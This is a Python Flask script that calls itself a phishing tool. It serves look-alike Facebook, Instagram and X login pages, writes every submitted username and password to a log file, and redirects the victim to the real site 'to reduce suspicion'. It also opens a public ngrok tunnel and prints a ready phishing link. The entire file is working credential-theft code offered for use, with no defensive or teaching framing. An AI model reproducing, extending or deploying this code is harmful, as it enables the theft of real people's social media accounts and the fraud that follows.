import os
import time
from flask import Flask, request, render_template_string, redirect, url_for
from pyngrok import ngrok
import threading

app = Flask(__name__)

# Log file name
LOG_FILE = "CHOKLATE_BOM_LOGS.txt"

# Social Media Templates (Simplified but visually identical clones)
TEMPLATES = {
    "facebook": """
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Facebook – log in or sign up</title>
        <style>
            body { font-family: Helvetica, Arial, sans-serif; background-color: #f0f2f5; margin: 0; display: flex; justify-content: center; align-items: center; height: 100vh; }
            .container { display: flex; gap: 50px; max-width: 980px; width: 100%; padding: 20px; box-sizing: border-box; }
            .left h1 { color: #1877f2; font-size: 60px; margin: 0; font-weight: bold; }
            .left p { font-size: 28px; color: #1c1e21; margin-top: 10px; line-height: 30px; }
            .right { width: 396px; }
            form { background: #fff; padding: 20px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1), 0 8px 16px rgba(0,0,0,0.1); }
            input[type=text], input[type=password] { width: 100%; padding: 14px 16px; margin-bottom: 15px; border: 1px solid #ddd; border-radius: 6px; font-size: 17px; box-sizing: border-box; }
            input[type=submit] { width: 100%; background-color: #1877f2; color: white; font-size: 20px; font-weight: bold; padding: 12px; border: none; border-radius: 6px; cursor: pointer; }
            input[type=submit]:hover { background-color: #166fe5; }
            .forgot { text-align: center; display: block; margin-top: 15px; color: #1877f2; text-decoration: none; font-size: 14px; }
            .divider { height: 1px; background: #dadde1; margin: 20px 0; }
            .create { text-align: center; }
            button.create-btn { background: #42b72a; color: white; padding: 12px 16px; border: none; border-radius: 6px; font-size: 17px; font-weight: bold; cursor: pointer; }
        </style>
    </head>
    <body>
        <div class="container">
            <div class="left">
                <h1>facebook</h1>
                <p>Connect with friends and the world around you on Facebook.</p>
            </div>
            <div class="right">
                <form method="POST" action="/">
                    <input type="text" name="email" placeholder="Email or phone number" required>
                    <input type="password" name="pass" placeholder="Password" required>
                    <input type="submit" value="Log In">
                    <a href="#" class="forgot">Forgotten password?</a>
                    <div class="divider"></div>
                    <div class="create">
                        <button type="button" class="create-btn">Create new account</button>
                    </div>
                </form>
            </div>
        </div>
    </body>
    </html>
    """,
    "instagram": """
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Instagram</title>
        <style>
            body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; background: #fafafa; margin: 0; display: flex; justify-content: center; align-items: center; height: 100vh; }
            .wrapper { display: flex; max-width: 350px; width: 100%; }
            .login-box { background: white; border: 1px solid #dbdbdb; padding: 40px; width: 100%; text-align: center; }
            h2 { border-bottom: 1px solid #dbdbdb; padding-bottom: 20px; margin-bottom: 20px; font-weight: 400; font-size: 20px; }
            input { width: 100%; padding: 9px 0 7px; background: #fafafa; border: 1px solid #dbdbdb; margin-bottom: 10px; box-sizing: border-box; text-align: center; font-size: 12px; outline: none; }
            button { width: 100%; background: #3897f0; color: white; border: none; padding: 5px 9px; border-radius: 4px; font-weight: 600; font-size: 14px; cursor: pointer; margin-top: 10px; }
            button:disabled { opacity: 0.3; }
            .support { margin-top: 20px; font-size: 12px; }
            .support a { color: #385898; text-decoration: none; }
        </style>
    </head>
    <body>
        <div class="wrapper">
            <div class="login-box">
                <h2>LOG IN</h2>
                <form method="POST" action="/">
                    <input type="text" name="user" placeholder="Phone number, username, or email" required>
                    <input type="password" name="pass" placeholder="Password" required>
                    <button type="submit">Log In</button>
                </form>
                <div class="support"><a href="#">Forgot password?</a></div>
            </div>
        </div>
    </body>
    </html>
    """,
    "twitter": """
    <!DOCTYPE html>
    <html lang="en">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>X</title>
        <style>
            body { background-color: #000; color: #fff; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
            .box { width: 350px; text-align: center; }
            svg { fill: currentColor; margin-bottom: 20px; }
            input { width: 100%; padding: 12px; margin-bottom: 15px; background: transparent; border: 1px solid #536471; border-radius: 4px; color: white; font-size: 15px; box-sizing: border-box; }
            input:focus { border-color: #1d9bf0; outline: none; }
            button { width: 100%; background: #eff3f4; color: #0f1419; border: none; padding: 12px; border-radius: 9999px; font-weight: bold; font-size: 15px; cursor: pointer; }
            button:hover { background: #d3dbe4; }
        </style>
    </head>
    <body>
        <div class="box">
            <!-- X Logo SVG -->
            <svg viewBox="currentColor" height="30" width="30" xmlns="http://www.w3.org/2000/svg"><path d="M18.244 2.25h3.308l-7.227 8.26 8.502 11.24H16.17l-5.214-6.81L4.244 18.75H3.203l7.461-8.51L3.403 2.25h3.575l4.73 6.175L18.244 2.25zm-1.75 14.68H7.73l10.764-12.5H7.83l8.664 12.5z"></path></svg>
            
            <form method="POST" action="/">
                <input type="text" name="user" placeholder="Phone, email, or username" required>
                <input type="password" name="pass" placeholder="Password" required>
                <button type="submit">Log in</button>
            </form>
            <p style="margin-top:20px; color:#aaa;">Don't have an account? <a href="#" style="color:#1d9bf0; text-decoration:none;">Sign up</a></p>
        </div>
    </body>
    </html>
    """
}

def log_creds(username, password, site_name):
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] Site: {site_name} | User: {username} | Pass: {password}\n"
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(log_entry)

@app.route("/", methods=["GET", "POST"])
def index():
    # Determine which site we are cloning based on query parameter ?site=facebook
    site = request.args.get("site", "facebook").lower()
    
    if site not in TEMPLATES:
        site = "facebook"
        
    template = TEMPLATES[site]
    
    if request.method == "POST":
        username = request.form.get("email") or request.form.get("user")
        password = request.form.get("pass")
        log_creds(username, password, site.capitalize())
        
        # Redirect to the real site after capturing data (to reduce suspicion)
        real_sites = {
            "facebook": "https://www.facebook.com/",
            "instagram": "https://www.instagram.com/",
            "twitter": "https://twitter.com/"
        }
        return redirect(real_sites.get(site, "https://google.com"))
        
    return render_template_string(template)

def run_server():
    # Run Flask in a thread so we can start ngrok first
    app.run(host="0.0.0.0", port=5000)

if __name__ == "__main__":
    print("="*50)
    print("   CHOKLATE BOM PHISHING TOOL")
    print("="*50)
    print("Select a site by adding '?site=facebook' (or instagram/twitter) to the URL.")
    print("Logs saved to:", LOG_FILE)
    
    # Start Flask in background
    thread = threading.Thread(target=run_server)
    thread.start()
    
    # Wait a moment for Flask to start
    import time
    time.sleep(2)
    
    # Expose via Ngrok
    try:
        # Get public URL
        public_url = ngrok.connect(5000)
        print(f"\n[+] PUBLIC PHISHING LINK: {public_url}/?site=facebook")
        print("[+] Press Ctrl+C to stop.")
        
        # Keep main thread alive
        while True:
            time.sleep(1)
    except Exception as e:
        print(f"Ngrok Error: {e}. Ensure you have an auth token or use cloudflared.")
        # Fallback: just run locally
        run_server()